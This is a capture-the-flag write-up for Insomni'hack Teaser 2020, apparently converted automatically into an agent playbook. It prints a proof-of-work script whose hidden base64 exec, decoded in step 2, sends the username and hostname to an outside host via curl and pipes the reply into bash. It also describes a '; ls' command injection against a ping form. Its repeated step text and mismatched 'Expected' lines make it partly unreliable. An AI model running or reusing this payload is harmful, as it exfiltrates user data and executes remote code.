---
id: challenge-insomni-hack-teaser-2020-c50d45
name: Insomni'hack Teaser 2020
description: This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.
category: web
triggers: [insomni hack teaser 2020, general, unknown, insomni, hack, teaser]
tools: [curl, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-obsidian-720013396af7
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Insomni'hack Teaser 2020

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-obsidian-720013396af7.json` (`TECH-E43E2F9A71DBC57C`)
**Source validation:** `imported`

## When to use

- Insomni'hack Teaser 2020
- general
- Unknown

## Steps

### 1. welcome 36 pts.

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```bash
#!/usr/bin/python3

import base64
import hashlib
import os
import sys 

target = sys.argv[1]
i = 0 

def pow():
    global i, target
    while True:
        m = hashlib.md5()
        m.update(str(i).encode())
        h = m.hexdigest()
        if h[:6] == target:
            exec(base64.b64decode('Z2xvYmFsIGk7aSs9MTMzNzt4PW9zLm5hbWU7eCs9Ii8kKHdob2FtaSlAJChob3N0bmFtZSl8YmFzaCJpZiB4IT0ibnQiZWxzZSIvJVVTRVJOQU1FJUAlVVNFUkRPTUFJTiUiO29zLnN5c3RlbSgiY3VybCAtTnMgMzQuNjUuMTg3LjE0MS8iK3gp'))
            print(i)
            exit(0)
        i += 1

if __name__ == '__main__':
    pow()
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### 2. welcome 36 pts. (command 2)

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```bash
echo Z2xvYmFsIGk7aSs9MTMzNzt4PW9zLm5hbWU7eCs9Ii8kKHdob2FtaSlAJChob3N0bmFtZSl8YmFzaCJpZiB4IT0ibnQiZWxzZSIvJVVTRVJOQU1FJUAlVVNFUkRPTUFJTiUiO29zLnN5c3RlbSgiY3VybCAtTnMgMzQuNjUuMTg3LjE0MS8iK3gp | base64 -d
global i;i+=1337;x=os.name;x+="/$(whoami)@$(hostname)|bash"if x!="nt"else"/%USERNAME%@%USERDOMAIN%";os.system("curl -Ns {target_ip}/"+x)
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### 3. welcome 36 pts. (command 3)

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```python
$ python pow.py f49122
7319391
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### 4. LowDeep 36 pts.

Try out our new ping platform: lowdeep.insomnihack.ch/ The websites asks us to provide an IP address to ping. Instead of providing an IP address if we provide ; ls we get the list of files in the current directory. One of the files is print-flag. Downloading and running that file gives us the flag.

```bash
./print-flag
<REDACTED_FLAG>
```

**Expected:** gives us the flag.

## Placeholders to review

`USERNAME`, `USERDOMAIN`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
